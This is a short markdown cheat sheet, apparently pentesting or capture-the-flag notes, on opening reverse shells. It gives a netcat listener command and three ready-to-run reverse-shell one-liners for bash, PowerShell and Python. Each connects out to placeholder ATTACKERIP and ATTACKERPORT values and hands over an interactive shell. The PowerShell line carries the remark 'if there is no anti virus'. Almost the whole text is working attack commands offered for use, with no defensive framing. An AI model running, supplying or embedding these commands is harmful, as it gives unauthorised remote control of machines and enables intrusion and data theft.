# Reverse Shell

## Opening a listen port
* Open up a listening port on the machine you want to be the host ```nc -nlv -p port```

## Connect to the port
* There are many ways to do this.
* On a linux machine use ```bin/bash -i >& /dev/tcp/ATTACKERIP/ATTACKERPORT 0>&1``` on the target
* On windows if there is no anti virus use ```powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"```
* You can also use a python one liner such as ```python3 -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKERIP",ATTACKERPORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/sh")'```